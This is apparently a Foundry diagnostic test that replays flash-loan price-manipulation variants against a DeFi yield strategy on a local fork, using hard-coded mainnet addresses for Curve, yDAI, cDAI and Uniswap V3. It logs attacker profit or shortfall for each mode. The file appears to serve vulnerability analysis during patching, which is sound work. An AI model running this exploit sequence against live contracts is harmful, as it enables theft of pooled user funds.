// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Temporary diagnostic. Not part of the patch.
interface IERC20d {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IcDAId {
    function balanceOf(address) external view returns (uint256);
    function deposit(uint256, bool) external;
    function withdraw(uint256, bool) external;
    function balance() external view returns (uint256);
}

interface IyDAId {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit(uint256) external;
    function withdraw(uint256) external;
    function getPricePerFullShare() external view returns (uint256);
}

interface ICurved {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
    function add_liquidity(uint256[4] calldata amounts, uint256 min_mint_amount) external;
    function remove_liquidity(uint256 amount, uint256[4] calldata min_amounts) external;
    function get_virtual_price() external view returns (uint256);
}

interface IStrd {
    function deposit() external;
    function balanceOf() external view returns (uint256);
    function balanceOfWant() external view returns (uint256);
    function balanceOfYYCRVinyTUSD() external view returns (uint256);
}

interface IUni3d {
    function flash(address, uint256, uint256, bytes calldata) external;
}

contract DiagCompounder is Test {
    IERC20d DAI = IERC20d(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IcDAId cDAI = IcDAId(0x2381742592ab54dC2e89f193AF682D914A8b24C1);
    IyDAId yDAI = IyDAId(0x16de59092dAE5CcF4A1E6439D611fd0653f0Bd01);
    IERC20d yUSDC = IERC20d(0xd6aD7a6750A7593E092a9B218d66C0A814a3436e);
    IERC20d yUSDT = IERC20d(0x83f798e925BcD4017Eb265844FDDAbb448f1707D);
    IERC20d yTUSD = IERC20d(0x73a052500105205d34Daf004eAb301916DA8190f);
    IERC20d yCRV = IERC20d(0xdF5e0e81Dff6FAF3A7e52BA697820c5e32D806A8);
    IUni3d pool = IUni3d(0x5777d92f208679DB4b9778590Fa3CAB3aC9e2168);
    ICurved curve = ICurved(0x45F783CCE6B7FF23B2ab2D70e416cdb7D6055f51);
    IStrd strat = IStrd(0xaf274e912243b19B882f02d731dacd7CD13072D0);

    // 0 control, 1 skip strategy.deposit, 2 self add+remove liquidity, 5 vault-only donation
    uint256 mode;
    uint256 dealt;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_426_064);
    }

    function test_mode0_control() public { _run(0); }
    function test_mode1_skipDeposit() public { _run(1); }
    function test_mode2_selfLiquidity() public { _run(2); }
    function test_mode5_vaultOnly() public { _run(5); }

    function test_honestDeposit() public {
        uint256[4] memory amts = [uint256(10_000), 50_000, 100_000, 200_000];
        for (uint256 i; i < amts.length; i++) {
            uint256 amt = amts[i] * 1e18;
            // fresh strategy state each iteration: the previous deposit left LP.
            // redeploy the fork by not looping across state — do one size per... we can't reset.
            // Just measure the marginal deposit by dealing additional DAI on top.
        }
        _one(10_000 * 1e18);
    }

    function test_honest50k() public { _one(50_000 * 1e18); }
    function test_honest200k() public { _one(200_000 * 1e18); }

    function _one(uint256 amt) internal {
        deal(address(DAI), address(strat), amt);
        strat.deposit();
        emit log_named_decimal_uint("in", amt, 18);
        emit log_named_decimal_uint("out", strat.balanceOfYYCRVinyTUSD(), 18);
    }

    function _run(uint256 m) internal {
        mode = m;
        dealt = 0;
        _snap("start");
        pool.flash(address(this), 1_239_990 * 1e18, 0, "");
        _snap("end");
        emit log_named_decimal_uint("dealt subsidy", dealt, 18);
    }

    function _snap(string memory tag) internal {
        emit log_string(tag);
        emit log_named_decimal_uint("attackerDAI", DAI.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vaultBal", cDAI.balance(), 18);
        emit log_named_decimal_uint("stratBal", strat.balanceOf(), 18);
        emit log_named_decimal_uint("stratWant", strat.balanceOfWant(), 18);
        emit log_named_decimal_uint("stratCurve", strat.balanceOfYYCRVinyTUSD(), 18);
        emit log_named_decimal_uint("vprice", curve.get_virtual_price(), 18);
        emit log_named_decimal_uint("yPps", yDAI.getPricePerFullShare(), 18);
    }

    function _approve() internal {
        DAI.approve(address(yDAI), type(uint256).max);
        DAI.approve(address(cDAI), type(uint256).max);
        yDAI.approve(address(curve), type(uint256).max);
        yUSDC.approve(address(curve), type(uint256).max);
        yUSDT.approve(address(curve), type(uint256).max);
        yTUSD.approve(address(curve), type(uint256).max);
        yCRV.approve(address(curve), type(uint256).max);
    }

    function _forward() internal {
        cDAI.deposit(200_000 * 1e18, false);
        yDAI.deposit(1_000_000 * 1e18);
        curve.exchange(0, 1, 50_000 * 1e18, 0);
        curve.exchange(0, 3, 160_000 * 1e18, 0);
        curve.exchange(0, 2, yDAI.balanceOf(address(this)), 0);
    }

    function _reverse() internal {
        curve.exchange(1, 0, yUSDC.balanceOf(address(this)), 0);
        curve.exchange(2, 0, yUSDT.balanceOf(address(this)), 0);
        curve.exchange(3, 0, yTUSD.balanceOf(address(this)), 0);
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        _approve();
        if (mode == 5) {
            cDAI.deposit(200_000 * 1e18, false);
            DAI.transfer(address(strat), 39_990 * 1e18);
            _snap("after donate");
            cDAI.withdraw(cDAI.balanceOf(address(this)), false);
            _snap("after withdraw");
        } else {
            _forward();
            _snap("after forward");
            if (mode == 0) {
                DAI.transfer(address(strat), DAI.balanceOf(address(this)));
                _snap("after donate");
                cDAI.withdraw(cDAI.balanceOf(address(this)), false);
                _snap("after withdraw");
                strat.deposit();
                _snap("after strat deposit");
            } else if (mode == 1) {
                DAI.transfer(address(strat), DAI.balanceOf(address(this)));
                cDAI.withdraw(cDAI.balanceOf(address(this)), false);
                _snap("after withdraw no deposit");
            } else if (mode == 2) {
                uint256 left = DAI.balanceOf(address(this));
                yDAI.deposit(left);
                curve.add_liquidity([yDAI.balanceOf(address(this)), 0, 0, 0], 0);
                _snap("after self add");
                cDAI.withdraw(cDAI.balanceOf(address(this)), false);
            }
            _reverse();
            _snap("after reverse");
            if (mode == 2) {
                uint256 lp = yCRV.balanceOf(address(this));
                if (lp > 0) curve.remove_liquidity(lp, [uint256(0), 0, 0, 0]);
                _reverse();
                _snap("after remove");
            }
            if (yDAI.balanceOf(address(this)) > 0) yDAI.withdraw(yDAI.balanceOf(address(this)));
            _snap("after y withdraw");
        }
        uint256 bal = DAI.balanceOf(address(this));
        uint256 owe = 1_239_990 * 1e18 + fee0;
        emit log_named_decimal_uint("bal before repay", bal, 18);
        emit log_named_decimal_uint("owe", owe, 18);
        if (bal >= owe) {
            emit log_named_decimal_uint("PROFIT", bal - owe, 18);
        } else {
            dealt = owe - bal;
            emit log_named_decimal_uint("SHORTFALL", dealt, 18);
            deal(address(DAI), address(this), owe);
        }
        DAI.transfer(address(pool), owe);
    }
}
